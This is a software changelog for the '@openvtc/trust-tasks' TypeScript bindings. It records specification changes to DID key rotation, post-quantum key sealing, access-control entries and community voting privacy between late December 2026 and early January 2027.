# Changelog — `@openvtc/trust-tasks`

All notable changes to the TypeScript bindings package.

This file starts at 0.15.0. Earlier releases are in the git history of
`trust-tasks-ts/`; `trust-tasks-rs/CHANGELOG.md` records the changes the two
libraries shipped together, which is most of them.

The format follows [Keep a Changelog](https://keepachangelog.com/en/1.1.0/).
The package versions over **its own API** — what a consumer compiles against —
not over `SPEC.md`. Below 1.0 a breaking change bumps the leading non-zero
component.

## 0.33.12 — 2027-01-02


### Specifications

- **vta/dids, persona**: Declare capabilityStranded in retire 1.7 and rotate 1.8, and say what three texts left open (#1751)

* spec(persona, vta/dids, vta/contexts/secrets): say what an absent profileId, a replacement and an earlier bundle mean

- **acl**: Move an access entry to another context in one step (#1745)

* spec(acl): move an access entry to another context in one step

  `acl/update` takes no context away and `acl/revoke` adds none, so a move took
  two tasks, with both sets of contexts in between, and an entry that lets a
  service fetch its keys could not be moved at all.

  `acl/change-act/0.1` does it in one write, or not at all. The administrator
  must administer the old and the new contexts, and nobody moves their own
  entry. The audit trail shows access taken away and access given, and the
  approval rules for both hold the move. Additive capabilities are named in the
  request.

  The conventions and `acl/update/0.6` point to it. Bindings regenerated.

## 0.33.11 — 2027-01-01


### Specifications

- **vta/contexts/secrets**: A replaced signing key does not make a bundle incomplete (#1738)

* spec(vta/contexts/secrets): a replaced signing key does not make a bundle incomplete

  After a switch the agent no longer releases the old signing key, while the DID document lists it until the holder has answered. Read literally, every bundle was then incomplete, the holder could not answer, and the change never ended. A verified switch or retire notice that replaces the key, with an active key of the same type in the bundle and the document, now settles it. Draft 2.0, prose only.

- **vtc**: A removed room may wait for its identifier's witnesses (#1744)

* spec(vta): agent names, passkeys and room retirement with witnesses

  A did:webvh log may name witnesses, and its next entry then waits for
  them. New versions say so in the answer: vta/webvh/agent-name/{set,
  enable,disable,remove}/1.1, vta/passkey-vms/enroll-submit/0.3,
  vta/passkey-vms/revoke/0.2 and rooms/owner/retire/0.4.

- **vta**: Agent names, passkeys and room retirement with witnesses (#1739)

* spec(vta): agent names, passkeys and room retirement with witnesses

  A did:webvh log may name witnesses, and its next entry then waits for
  them. New versions say so in the answer: vta/webvh/agent-name/{set,
  enable,disable,remove}/1.1, vta/passkey-vms/enroll-submit/0.3,
  vta/passkey-vms/revoke/0.2 and rooms/owner/retire/0.4.

- **vta/contexts/secrets**: A service can say beforehand that it cannot follow a key change (#1740)

A planned change can be ended only until its new keys are published. A service
  learned which keys go at the last step, and could only stay silent when it
  could not work without them.

  `changed/0.4` names the keys that are replaced, each with the key that takes
  its place, from the first notice on. `adopted/0.4` adds the answer `declined`,
  with a reason. It moves nothing: the change waits, and the administrator
  decides. `vta/dids/changes/list/0.4` shows it. All three extend 0.3.

## 0.33.10 — 2026-12-31


### Added

- **vta/webvh/witnesses**: The list of witnesses a VTA may use (#1734)


### Specifications

- **vta/webvh/dids**: Entries that wait for witnesses (#1732)

update/1.6 and rotate-keys/1.2 say whether the new entry is in force or waits
  for the log's witnesses. get/1.1 shows a waiting entry and the witness proofs.
  rotate-keys/1.2 takes `compromised`: the keys are stopped at once, also while
  the witnesses have not signed. The shared rules are in
  vta/webvh/_shared/0.1/CONVENTIONS.md.

## 0.33.9 — 2026-12-31


### Specifications

- **vtc/members/personhood/assert**: Prove control of a relationship DID (#1730)

* spec(vtc/members/personhood/assert): prove control of a relationship DID

  A witness credential is about one DID. Where a member uses a separate DID with
  the counterparty, nothing in the credential names the member.

  `assert/0.3` adds the optional `relationshipProofs`: a statement signed by the
  relationship DID, for this member, this community, this challenge and one
  credential. The text says what the community learns from it, and that it keeps
  neither the statement nor the link. It extends 0.2.

  The Go and Dart libraries are not regenerated in this commit.

## 0.33.8 — 2026-12-31


### Specifications

- **vta/dids**: Let an error to an unknown sender be unsigned (#1728)

* spec(vta/dids): let an error to an unknown sender be unsigned

  Conventions 0.7, section 21.5 item 7, asks a service with both kinds of
  keys to sign every reply with both, errors included. An error repeats
  values of the request, so signing one for anybody signs text a stranger
  chose, and a proof set makes it much larger than the request.

  An error may now be unsigned where no proof of the request verified, or
  where the service does not know its sender. Its recipient does not take
  it for an acknowledgement or for a refusal that changes state.

- **vtc/elections, vta/pcs**: Say what a small group vote without a result shows; receipts list with registration details (#1727)

* spec(vta): read answers name a DID of up to 8,192 characters

  Seven answers of the `vta/*` families name the client that wrote or changed
  something, with a bound of 2,048 characters. A post-quantum `did:peer:2` is up
  to about 7,740 characters, so an answer that names such a client fits no
  published version.

  New versions, each extending the one before, with 8,192 characters for the DIDs
  in the answer and nothing else changed:

  - `vta/memory/get/0.4` and `vta/memory/list/0.5` (`writer`), with
    `vta/_shared/0.14/memory-record`;
  - `vta/calendar/settings/show/0.2` and `update/0.2` (`updatedBy`), with
    `vta/calendar/_shared/0.5`;
  - `vta/collection/settings/show/0.2` and `set/0.2` (`changedBy`), with
    `vta/collection/_shared/0.2`;
  - `vta/restore/status/0.2` (`stagedBy`, `sourceDid`, `hostedDidsDetached`).

  `memory/list/0.5` keeps the unbounded request `cursor` of 0.4, because an
  extension may only add; its entry in the bounds baseline moves with it.

## 0.33.7 — 2026-12-31


### Specifications

- **vta**: Read answers name a DID of up to 8,192 characters (#1724)

* spec(vta): read answers name a DID of up to 8,192 characters

  Seven answers of the `vta/*` families name the client that wrote or changed
  something, with a bound of 2,048 characters. A post-quantum `did:peer:2` is up
  to about 7,740 characters, so an answer that names such a client fits no
  published version.

  New versions, each extending the one before, with 8,192 characters for the DIDs
  in the answer and nothing else changed:

  - `vta/memory/get/0.4` and `vta/memory/list/0.5` (`writer`), with
    `vta/_shared/0.14/memory-record`;
  - `vta/calendar/settings/show/0.2` and `update/0.2` (`updatedBy`), with
    `vta/calendar/_shared/0.5`;
  - `vta/collection/settings/show/0.2` and `set/0.2` (`changedBy`), with
    `vta/collection/_shared/0.2`;
  - `vta/restore/status/0.2` (`stagedBy`, `sourceDid`, `hostedDidsDetached`).

  `memory/list/0.5` keeps the unbounded request `cursor` of 0.4, because an
  extension may only add; its entry in the bounds baseline moves with it.

- **vta/dids/changes**: Show and close a removal that did not wait for its holder (#1723)

* spec(vta/contexts/secrets): tell a holder that its key was removed without its switch

  A planned change can remove a key its holder still uses, where an
  administrator acknowledges that the holder will lose it. The holder had no
  notice of it: `retire` follows the holder's own switch, and `revoke` says that
  the key was compromised.

  `changed/0.3` adds the phase `removed`. It names the key ids that left the
  document and, for a key id that now names another key, the public key it had.
  `adopted/0.3` adds the answer. Both extend 0.2.

- **vta/pcs/voter/read**: 0.10 signs elections/list/0.7, which marks a small group vote (#1721)

* spec(vtc/elections, vta/pcs, vtc/boards, vtc/events/meeting): mark small group votes, and take the manifest with its texts

  `elections/list/0.7`, `boards/show/0.3`, `boards/ideas/decide/0.3`,
  `boards/ideas/select/0.2`, `events/meeting/motions/open/0.3` and
  `events/meeting/show/0.2` say that an election is a small group vote, as
  `ballotSecrecy: false` (VTI-VOT-067). Each extends the version before it.

  An idea's and a motion's election is created under the rules of
  `elections/create/0.6`: registered with `voting/election/register/0.5`, held to
  the crowd floor by the tickets issued. A board shows the floor, and why an
  election will have no result.

  `vta/pcs/voter/register`, `vote` and `vote-encrypted` 0.7 take the manifest with
  its texts and refuse its projection (VTI-VOT-014).

  Links to the earlier `vta/pcs` versions are moved by the registry's own script.

- **vta/dids/changes**: Let a started request for new keys wait again (#1720)

* spec(vta/dids/changes): let a started request for new keys wait again

  A rotation started for a holder's request can be ended before it is
  published. changes/request/status 0.2 and changes/request 0.2 say that the
  request then waits again, and what a client of 0.1 sees. The published
  versions and definitions stay as they are.

- **vtc/elections**: The small-group mark and the question texts, everywhere a vote appears (#1717)

* spec(vtc/elections, vta/pcs, vtc/boards, vtc/events/meeting): mark small group votes, and take the manifest with its texts

  `elections/list/0.7`, `boards/show/0.3`, `boards/ideas/decide/0.3`,
  `boards/ideas/select/0.2`, `events/meeting/motions/open/0.3` and
  `events/meeting/show/0.2` say that an election is a small group vote, as
  `ballotSecrecy: false` (VTI-VOT-067). Each extends the version before it.

  An idea's and a motion's election is created under the rules of
  `elections/create/0.6`: registered with `voting/election/register/0.5`, held to
  the crowd floor by the tickets issued. A board shows the floor, and why an
  election will have no result.

  `vta/pcs/voter/register`, `vote` and `vote-encrypted` 0.7 take the manifest with
  its texts and refuse its projection (VTI-VOT-014).

  Links to the earlier `vta/pcs` versions are moved by the registry's own script.

- **vta/contexts/secrets/changed**: Tell the holder of a key that it was removed (#1716)

* spec(vta/contexts/secrets): tell a holder that its key was removed without its switch

  A planned change can remove a key its holder still uses, where an
  administrator acknowledges that the holder will lose it. The holder had no
  notice of it: `retire` follows the holder's own switch, and `revoke` says that
  the key was compromised.

  `changed/0.3` adds the phase `removed`. It names the key ids that left the
  document and, for a key id that now names another key, the public key it had.
  `adopted/0.3` adds the answer. Both extend 0.2.

- **vta/contexts/secrets**: 2.0 never reads an incomplete bundle as a withdrawal (#1719)

* spec(vta/contexts/secrets): 2.0 never reads an incomplete bundle as a withdrawal

  Producer item 7 told a holder to destroy every active key a newer bundle
  does not carry, an empty bundle included. A recipient part-way through a
  change of the DID's keys can give such a bundle, and the holder then
  destroyed the keys it ran on while its DID document still listed them.

  A bundle after which the holder would have no key for a use its document
  lists is now incomplete: it installs and withdraws nothing, and the holder
  asks again. A recipient must not answer with one because a change is
  unfinished; it releases the keys the current document lists, or refuses
  with `unavailable`. Withdrawal by the DID's log, by a `revoke` notice and
  by `failedPrecondition` stands.

  Wording only; no member, type or constraint changes, so 2.0 is amended in
  place, as in #1686.

- **rooms/tier**: A room's tier in a statement signed by the room (#1718)

* spec(rooms/tier): a room's tier in a statement signed by the room

  `RoomTierStatement` (`rooms/_shared/0.1/tier.schema.json`) states a room's tier
  under the room's own signature, so that a member's agent can check the tier
  against the room's DID document.

  - `rooms/owner/state-tier/0.1`: the owner's key holder signs the statement,
    keeps it, and hands it to the room's hosts.
  - `rooms/tier/put/0.1`: an administrator gives it to a host, which checks it
    and keeps it.
  - `rooms/info/0.6` (extends 0.5): the host passes it on, and the text says how
    a member reads the tier, with and without a statement.

## 0.33.6 — 2026-12-29


### Added

- **vta/dids**: Raise an identity whose keys a service holds, new keys first (#1703)

* feat(vta/dids): raise an identity whose keys a service holds, new keys first

  An identity minted for a service before key roles has one signing key, and
  the service holds every key it has. It could not be raised to level 2, or
  to a post-quantum posture, without cutting the service off.

  - posture/set 1.2 and upgrade 1.7 can answer `waitingForHolder`, with the
    change, as keys/rotate 1.6 does. The new keys reach the service and are
    proved before one entry is published.
  - Conventions §22.10 has the rules. A raise adds keys and removes none. The
    keys the identity had stay in use, are named in `carried`, and are replaced
    by two rotations afterwards. It lists each point where a raise can stop, and
    the way back from it.
  - A change may be of kind `raise`, and a preview may warn
    `carriedKeysInUse`.
  - secrets/changed 0.2: for a raise, `switch` is sent once the entry is
    published. Nothing is replaced, and verifiers may require the new
    signature from then on.

- **vault/sign-trust-task**: Sign with a proof set where the recipient needs one (#1702)

* spec(vault): sign-trust-task 0.5 can sign with a proof set

  `vault/sign-trust-task` 0.1 to 0.4 fix the proof of the signed envelope to one `eddsa-jcs-2022` proof. A recipient whose DID document is `hybrid` or `pq` refuses that from a principal that publishes an ML-DSA key for the same purpose, and every recipient that applies the posture rules refuses it from a `pq` principal. So a `hybrid` or `pq` identity whose keys stay with its vault maintainer could not sign for such a recipient.

  0.5 lets the maintainer sign with the principal's classical and ML-DSA keys:

  - `signedEnvelope.proof` is a proof set when the recipient is `hybrid` or `pq`, or the principal is `pq`, and one proof otherwise. The caller does not choose the form. It learns which it got from the JSON type, an array or an object, and must accept both and forward the proof unchanged.
  - A principal whose document lists no ML-DSA key is signed for with one proof and no error, as under 0.4.
  - When a set is called for and the maintainer cannot sign with the ML-DSA key the document publishes, it refuses with `notSignable` and the new reason `postQuantumKeyUnavailable`, never answering with the classical proof alone.
  - A recipient whose document cannot be read gets one proof, and the maintainer records its DID.

  Requests are those of 0.4. A maintainer that also serves 0.4 and earlier keeps signing those with one proof. References to 0.4 in the approval specifications now name 0.5.



### Specifications

- **keys, rooms, vta/dids**: Correct what is signed, which proofs a reader needs and who may create (#1708)
- **vta, vtc**: Say what a creation, a rotation and an offline import did (#1709)

- vta/dids/create 1.6: the response gains the optional `primary`, which tells a
    service that created an identity under `context-did-create` whether the new
    DID became its context's primary DID.
  - vta/dids/keys/rotate 1.7: the preview warns `roleLosesAlgorithm` where a
    `keyType` leaves the role without an algorithm it has now, and names it in
    `droppedAlgorithms`.
  - vtc/operator/offline-write 0.3: `command` gains `importBackup`, for
    `vtc admin import-backup`. Its `dids` holds the community's own DID.
  - vta/pcs/vote-encrypted 0.6, in place: the error code `parametersInvalid`, with
    the meaning vta/pcs/vote gives it.
  - vta/dids/changes list, advance and abort 0.2, in place and not yet in a
    library release: the change kind `lowering`, for the notice a holder gets
    after a move back to `classical`.

  The references to vta/dids/keys/rotate move to 1.7. The four libraries are
  regenerated.

- **vta/dids**: Say which published ML-DSA key makes the ML-DSA proof required (#1700)

`vta/dids/_shared` §21.5 says a `hybrid` or `pq` party requires the ML-DSA proof "wherever the signer publishes an ML-DSA key". It does not say under which verification relationship, so a verifier could refuse a request signed under `authentication` because the signer lists an ML-DSA key under `assertionMethod` only.

  A new item 6 names the relationship, as the framework's published-algorithm rule does (SPEC.md §4.7.4): the one the proof's `proofPurpose` names. A key listed only under another relationship does not require the proof.

  The clarification is made in place in 0.5, 0.6 and 0.7, which all carry §21.5. All three are drafts, and SPEC.md §5.2 has a rewording of a draft made within its version. No schema, generated library or bundle changes.

## 0.33.5 — 2026-12-27


### Added

- **vta/dids/changes**: See, advance, stop and ask for a key change that waits for a service (#1698)

## 0.33.4 — 2026-12-27


### Added

- **registry/did/rotate**: 0.3 answers that a rotation has started, with a reference to follow (#1695)


### Specifications

- **vta/dids/create**: A service's grant makes the new DID its context's primary DID (#1696)
- **vta/dids**: Hold a removed messaging key until messages queued for it have expired (#1694)

## 0.33.3 — 2026-12-27


### Specifications

- **rooms**: A record body, a profile and a revocation list may carry a proof set (#1692)

Adds rooms/_shared 0.6, where SealedRecordBody.proof and RevocationList.proof
  are one proof or a proof set, with the ML-DSA suites. An author signs with
  every algorithm its DID document publishes for assertionMethod, and readers
  check that it did.

  A room says its readers accept such proofs by listing proofSet in its
  profile's recordMembers. Until it does, an author who publishes an ML-DSA key
  does not write there, and is told why.

  New versions: rooms/keys/seal 0.4, rooms/keys/profile/write 0.4,
  rooms/owner/revoke 0.4, rooms/owner/retire 0.3, rooms/revocations/put 0.2 and
  rooms/revocations/get 0.2. Earlier versions are unchanged apart from links.

- **vta/pcs/voter/receipt**: Hold a receipt and its reveal to the cast it answers, in place (#1691)

receipt 0.2 accepted any cast the engine had built for the election. A
  ballot box that dropped a revote could answer it with the earlier cast's
  place on the board, and the voter was told `included`, then `revealed`.

  - receipt 0.2 items 4, 7.4 and 8.3: the receipt answers the cast sent as
    its `recipient`; another cast of the same ballot also passes, since the
    ballot box counts those once. An unknown recipient is `receiptInvalid`,
    unless the engine holds casts recorded without their key.
  - vote 0.6 item 11, vote-encrypted 0.6 item 8: record the one-time did:key
    and a MAC of the ballot under a secret that goes with the ticket, never a
    plain hash.

  A behaviour change with no schema, status or error code change. All three
  are `draft`, so it is made in place (SPEC 5.3).

- **vtc/elections/show**: 0.9 can show a small group vote and says it is not secret (#1689)

* spec(vtc/elections/show): 0.9 can show a small group vote and says it is not secret

## 0.33.2 — 2026-12-26


### Specifications

- **vta/pcs/vote**: 0.6 sends a voting/ballot/cast/0.2 document, whose receipt shows a committed cast (#1688)
- **vta/contexts/secrets**: 2.0 producer item 7 destroys only keys a newer bundle shows withdrawn (#1686)

A 2.0 response does not say whether its caller is the DID's holder of
  record, and a caller that is not, or is no longer, one is given the
  `active` keys alone. Item 7 told a holder to destroy every key a newer
  bundle does not carry, so a former holder of record loading an all-active
  bundle would destroy a `retiring` key before its `holdUntil`, ending the
  decryption hold VTI-KEY-236 and DID key-role conventions section 8 give it.

  Item 7 now reads a missing key by what the bundle shows. A bundle carrying
  a `staged` or `retiring` key was released to the holder of record, and any
  key it omits is withdrawn and destroyed, as before. Any other bundle shows
  only which keys are `active`: the holder destroys an `active` key it omits,
  keeps a `staged` or `retiring` key under the rules of its state, and never
  ends a hold before `holdUntil` on its strength. Nothing else (an earlier
  bundle, a `changed` notice) makes a bundle one to the holder of record,
  since the record can be removed (VTI-KEY-227) without the holder knowing.

  `bundleVersion` is defined over the DID's whole key set, not one caller's
  view, so every caller is told the same version. Wording and descriptions
  only; no member, type or constraint changes, so 2.0 is amended in place.

## 0.33.1 — 2026-12-25


### Added

- **hcp/grants/vta-answer**: The VTA's signed answer to a site's "which VTA?" code (0.1, draft) (#1655)

* feat(hcp/grants/vta-answer): the VTA's signed answer to a site's which-VTA code (0.1)

  A person's VTA, answering a site's which-VTA code, names itself to the
  site as the signed issuer of the answer, so the site can send its grant
  request there knowing which DID answered. Replaces the unsigned
  keyring/hcp/vta-answer/1.0 message.

  The flow that shows the code is a stopgap in the VTI links
  specification until wallets implement hcp-fetch; the task is retired
  with it. TS, Go and Dart bindings are regenerated.



### Specifications

- **vta/dids**: A VTA holds a mlkem1024p384 key in a DID's messaging role (#1658)

* spec(vta/dids): a VTA holds a mlkem1024p384 key in a DID's messaging role

  keys/create 0.6 and keys/export-secret 0.6 let a custodian create and
  release a mlkem1024p384 key (JOSE HPKE-10-KE, MLKEM1024-P384). A VTA could
  not yet publish it in a DID.

  - vta/dids/_shared 0.7: key-roles re-pinned to keys/_shared 0.6; the
    `messaging` role admits mlkem1024p384, in keyAgreement only, as a
    JsonWebKey (AKP) method per keys/_shared 0.6 section 11. No posture
    mints or counts it; it is added on request.
  - New versions: keys/add 1.6, keys/rotate 1.5, keys/revoke 1.6,
    keys/retire 1.6, keys/list 1.4, recover 1.6, upgrade 1.6 (each extends
    its predecessor). A rotation or revocation never switches a key between
    key-agreement types.
  - Tasks still pinned to the 0.5 key types (create 1.5, update 1.4,
    posture/set 1.1) refuse with vta/dids:unsupportedKeyType when the result
    would have to carry the key (conventions section 14 item 9); a key is
    never left out silently.
  - Link-only edits to six released specs, by fix-stale-references.
  - Bindings (TS, Go, Dart) regenerated.

  Not included: releasing the key in vta/contexts/secrets, which needs its
  own version after 2.0; keys/show, keys/list 0.x, keys/import and
  keys/set-exportability still pin keys/_shared 0.5.

- **acl**: A suspension cause for a removal that is not a revocation (AclEntry 0.6) (#1685)

* spec(acl): a suspension cause for a removal that is not a revocation (AclEntry 0.6)

  A maintainer removes entries other than by revocation, lapse or withdrawal:
  an entry goes when the context it was scoped to, or the identity it was held
  for, is deleted. Its dependants are suspended, but AclEntry 0.5's closed
  `Suspension.cause` list had no value for that departure, so a maintainer had
  to state `revoked`, which tells the reviewing administrator that a revocation
  was made, and a revocation record written, when neither was.

  - acl/_shared/0.6: appends `removed` to `Suspension.cause`; CONVENTIONS §15
    names the removal as a departure that suspends every dependant, tabulates
    each cause (item 8), and §17 says how to render a `removed` suspension to a
    0.5 reader (never with another cause).
  - New versions that pin it, each extending its predecessor: acl/show/0.6,
    acl/list/0.7, acl/suspended/list/0.2, acl/swap-key/0.4 (a rotation moves a
    suspension), acl/revoke/0.5 (a narrowing returns a suspended entry; the
    task itself never suspends with `removed`).
  - acl/grant/0.5, acl/update/0.6 and acl/suspended/re-establish/0.1 stay on
    AclEntry 0.5: none returns a suspended entry.
  - Lowers the acl/revoke member-description ratchet to hold the gain.

- **voting, vta, vtc**: Small group votes, for groups below the crowd floor (VTI-VOT-067) (#1683)

* spec(voting, vta, vtc): close gaps in the voting privacy rules: ticket count before decryption, no live board size, committed entry in the receipt, rules stated at trustee enrolment

- **voting, vta, vtc**: Close gaps in the voting privacy rules (#1681)

* spec(voting, vta, vtc): close gaps in the voting privacy rules: ticket count before decryption, no live board size, committed entry in the receipt, rules stated at trustee enrolment

## 0.33.0 — 2026-12-24


### Added

- **acl, auth**: AclEntry 0.5 (claimBy, delegator, redelegate, writer departure), swap-key 0.3, revoke 0.4, step-up show 0.2, challenge 0.2 (#1663)

* spec(acl): AclEntry 0.5 — ordinary entries and delegations, claimBy, writer and suspension (acl/grant 0.5, acl/update 0.6, acl/show 0.5, acl/list 0.6)

  Tracks VTI-ACL-002/004/053/071/073 and the bootstrap claim deadline of
  VTI-CLT-014, and the writer-departure draft (VTI-ACL-074 – 079,
  trustoverip/dtgwg-vti-spec#221).

  - acl/_shared 0.5: `delegator` (present only on a delegation) replaces
    `delegatedBy`; adds `redelegate`, maintainer-recorded `writer`,
    `claimBy` and `suspension`; new AclEntryIntent, Suspension, Dependant and
    SuspendedDependant definitions. CONVENTIONS §9 (ordinary entries and
    delegations), §14 (claim deadline), §15 (when a writer departs), §16
    (mapping 0.4 onto 0.5).
  - acl/grant 0.5 takes an AclEntryIntent: the writer can name only itself
    as delegator, an unclaimed writer writes for nobody else
    (writerUnclaimed), redelegate bounded per VTI-ACL-053.
  - acl/update 0.6 amends `redelegate`; never changes delegator, writer or
    claimBy; refuses amending a suspended entry.
  - acl/show 0.5 and acl/list 0.6 return AclEntry 0.5 and never redact a
    member that narrows the entry.
  - Sample documents in other specs move to the new versions; the example
    applications and library READMEs keep their acl/grant/0.3 pins
    (allowlisted) until they move with their code.

- **voting, vtc, vta**: VTI voting privacy (projection digest, commit-reveal, crowd floor, hourly batches) and community/booking task versions (#1664)

* spec(voting): text-free manifest projection, commit-then-reveal, crowd floor and hourly board batches

  Follows VTI-VOT-010 – 014, 054, 061 and 066 and VTI-CRD-053.

  voting/_shared/0.5 adds ManifestProjection (title, description, question
  text and option labels replaced by their SHA-256 multihash under the
  `…Digest` member names), TextDigest (base58btc SHA-256 multihash only),
  three board entries (committedCast, revealedCast, ticketCount) and
  crowdFloor and ticketsIssued on ElectionSummary. The manifest digest is the
  SHA-256 multihash of the JCS canonicalization of the manifest's projection,
  so it is identical whether computed from the manifest or the projection
  (CONVENTIONS §10.1).

  voting/election/register/0.5 takes the manifest or its projection, the new
  digest rule and a required crowdFloor (>= 10); refuses a credential roll
  that allows a result before close; states the commit-then-reveal and
  batched-publication lifecycle.

  voting/election/ticket-count/0.1 (new): after close, under a credential
  roll, the community's signed count of tickets issued, appended to the
  board; below the crowd floor nothing of the election is ever disclosed.

  voting/ballot/cast/0.2 (extends 0.1) commits an open cast until close;
  voting/election/close/0.2 (extends 0.1) reveals then tallies, after the
  ticket count under a credential roll; voting/trustees/decrypt/0.2 (extends
  0.1) refuses partials until the count reaches the floor
  (belowCrowdFloor); voting/board/read/0.3 (extends 0.2) and
  voting/board/head/0.2 (extends 0.1) publish only in hourly UTC batches
  and at close.

  vtc/elections/create/0.6 registers through register/0.5 (projection
  SHOULD for private boards), refuses a roll below the floor
  (belowCrowdFloor), cancels before voting opens below it, sends the ticket
  count after close; vtc/elections/certify/0.2 (extends 0.1) refuses while a
  committed cast is unrevealed or the ticket count is missing or below the
  floor.

- **ts, go**: Trust-task-error/0.7 and the two idempotencyKey standard codes (#1667)

Publishes trust-task-error/0.7, which extends 0.6 with idempotencyKeyReused
  and idempotencyOutcomeUnknown (SPEC §7.2 item 14, §8.3), and adds both codes to
  all four libraries. The HTTPS binding maps them to 409.

- **spec**: Add the framework 0.8.0 envelope and make it current (#1665)

Pins SPEC.md at canonical f80ffa86bcc9. The envelope adds the optional
  idempotencyKey. Specs may declare delivery and retryClass, and the build
  refuses retryClass none on a task with side effects. acl/change-role/0.1 gains
  the declarations Appendix A shows. New spec versions now target 0.8.0.



### Specifications

- **vta/dids**: Define a retiring key's hold and holdUntil, and release a removed messaging key to its holder of record alone, for decryption only (#1666)

vta/contexts/secrets/2.0 requires a holdUntil on every retiring key, but
  nothing defined its value, and DID key-role conventions 0.6 §8 called a key
  removed by a planned retirement `retired`, which 2.0 treats as withdrawn.
  That contradicted 2.0's own definition of `retiring` ("removed, or about to
  be removed") and §22.3 item 4's decryption hold, so a holder of record that
  restarted during the hold could not get back the key it is meant to keep.

  Conventions 0.6 (clarified in place, draft):
  - §8 defines the hold. A messaging key a holder of record holds stays
    `retiring` after the change that removes it, until that change's cache
    horizon. Every other key's hold ends at removal.
  - The key owner MUST record holdUntil when it publishes the removal
    (publication time + that change's horizon). Before then the planned hold is
    overlapUntil + horizon (overlapUntil for a key with no hold after removal).
    A key whose removal is unpublished is never past its hold. A later removal
    moves holdUntil, and the holder is told by the `retire` notice and keeps the
    latest value.
  - During the hold the key goes only to the holder of record, only through
    vta/contexts/secrets, for decryption only. Every other interface treats it
    as retired, and a revoked key is never released, with no exception.
  - §5.5 item 4, §10.2 phase 4, §10.3 and §22.3 item 4 follow.

## 0.32.4 — 2026-12-23


### Added

- **keys/unwrap-cek**: A custodian performs the private-key step of opening a JWE and returns the CEK (#1654)


### Specifications

- **vta/contexts/secrets/changed**: 0.2 adds a revoke phase with no decryption hold; adopted 0.2 answers it (#1660)

* spec(vta/contexts/secrets/changed): 0.2 adds a revoke phase with no decryption hold; adopted 0.2 answers it

  changed/0.1 sent a revocation for compromise as an `urgent` `retire`,
  so the holder kept the revoked keys to decrypt until `holdUntil`. A
  revoked or retired key must be refused for every use, decryption
  included.

  changed 0.2:
  - appends a `revoke` phase with a `revoke` member: the holder destroys
    the named keys at once, with no decryption hold, and fetches
    immediately; replacements published in the same change are in `add`;
  - `holdUntil` belongs to a planned `retire` only, `retire` never names
    a revoked key, and `urgent` is removed;
  - the holder fetches with
    https://trusttasks.org/spec/vta/contexts/secrets/2.0 and, after every
    fetch, destroys keys a higher `bundleVersion` no longer carries
    (2.0 producer item 7); it never fetches with 1.x;
  - a `revoke` the holder cannot verify against its key owner is
    advisory: it prompts a fetch and destroys nothing by itself;
  - possession challenges use the info string
    vta/contexts/secrets/changed/0.2;
  - a producer notifying a 0.1-only holder sends `retire` with
    `holdUntil` equal to the notice's `issuedAt`.
  No `extends`: `retire` changes meaning and a member is removed.

  adopted 0.2 (`extends: "0.1"`) appends `revoked` to `phase`: the
  holder destroyed every revoked key and loaded a bundle fetched after
  the notice that carries none of them.

  Bindings regenerated.

- **vta/contexts/secrets**: 2.0 seals the released keys to a single-use ML-KEM-1024 key (#1659)

* spec(vta/contexts/secrets): 1.2 seals the released keys to a single-use ML-KEM-1024 key

  1.1 returned a context's private keys as plaintext JSON in a signed
  response that is also the recipient's record of the release, so the keys
  reached response stores, duplicate-execution records and recorders, and
  a recorded response was only as safe as the channel's key establishment.

  1.2 follows external/credentials/issue/0.5:

  - the request carries `sealingKey`, a fresh raw ML-KEM-1024
    encapsulation key covered by the request's proof (ML-DSA proof
    required when the producer's DID lists one);
  - the response carries the keys only in `sealedSecrets`, a sealed
    transfer v3 bundle (ML-KEM-1024, HKDF-SHA384, AES-256-GCM) to that
    key with the PinnedOnly assertion; its cleartext is
    `ContextSecretsPayload` (`did`, `bundleVersion`, `secrets`), while
    `did`, `bundleVersion` and `bundleDigest` stay in the clear;
  - v3 is the only suite, so a producer floor never lowers or refuses it;
  - a retired or revoked key is never released, and a DID with no other
    key is refused with `failedPrecondition`, as keys/export-secret/0.6
    does for one key;
  - new codes `sealingKeyInvalid`, `failedPrecondition` and
    `responseTooLarge`; the response declares maxDocumentBytes 147456.

  1.1's key states, holder-of-record rule, refusal codes and
  entitlement-before-existence order are kept. No `extends`: the request
  gains a required member and the response drops `secrets`.

  The companion specs (changed/0.1, adopted/0.1) now say "1.1 or later",
  and keys/unwrap-cek/0.1 links 1.2. Bindings regenerated.

- **keys/export-secret**: 0.6 releases an mlkem1024p384 key; keys/create 0.6 creates one (#1657)

* spec(keys/export-secret): 0.6 releases an mlkem1024p384 key; keys/create 0.6 creates one

  keys/_shared/0.6 added the `mlkem1024p384` key type (JOSE HPKE-10-KE:
  ML-KEM-1024 + P-384, SHAKE256, AES-256-GCM) but no task could create or
  release one.

  - keys/create 0.6 extends 0.5 on _shared/0.6: accepts the key type.
  - keys/export-secret 0.6 extends 0.5 on _shared/0.6: returns the public
    key and the bare 32-byte seed as `u` + unpadded base64url (_shared/0.6
    §11.4), read by keyType. Release only over an end-to-end channel with
    post-quantum key establishment whose reply is sealed to a key the
    producer holds; otherwise `keys/export-secret:channelNotAccepted`.
    A 0.5 request naming the key is refused with keys:invalidArgument.
  - _shared/0.6 §1, §11.4: the version-cannot-carry-the-type case, and the
    multibase form of both halves (unreleased, edited in place).
  - keys/unwrap-cek 0.1 (unreleased): links follow export-secret 0.6; the
    sentence on keys/create updated.
  - Example key pair is draft-ietf-jose-hpke-pq-pqt-02 Appendix A.6.
  - Bindings regenerated (Rust, TS, Go, Dart).

  Not in this change: vta/dids and vta/contexts/secrets versions that admit
  the key in a DID role or a bundle; keys/show, list, import and
  set-exportability still pin _shared/0.5.

- **auth/oob/redeem**: 0.7 lets a declined login say, after approval, that the approver is not an administrator (#1656)

* spec(auth/oob/redeem): 0.7 lets a declined login say the approver is not an administrator

  A service that offers a login session to its administrators only (an
  operator console) declines an approver who is not one. With 0.6 the person
  at the browser, who has just approved on their phone, learns only that the
  request was declined, as though they had refused it themselves.

  0.7 adds an optional `reason` beside `{ "state": "declined" }`, a closed
  list with one value, `notAnAdmin` (service item 3b). It is given only for
  login, only after the approving identity has proved its DID and matched the
  number, and only for a refusal about that identity: never for a number
  mismatch, a failed carried document, an unknown DID, the person declining,
  a cancellation or any deviceEnrol request. The generic
  auth/oob:notAuthorized at prove and respond (CONVENTIONS rule 7) is
  unchanged. A failed membership re-check at redeem is answered
  `{ "state": "declined" }`, as deviceEnrol already is.

  Where `reason` may appear is stated in prose: a schema constraint on the
  other response shapes would keep 0.7 from declaring extends: "0.6".
  CONVENTIONS §6's sentence on declined reasons now names the one exception.

- **keys/_shared**: Add 0.6 with the mlkem1024p384 key type and its JWK form (#1653)

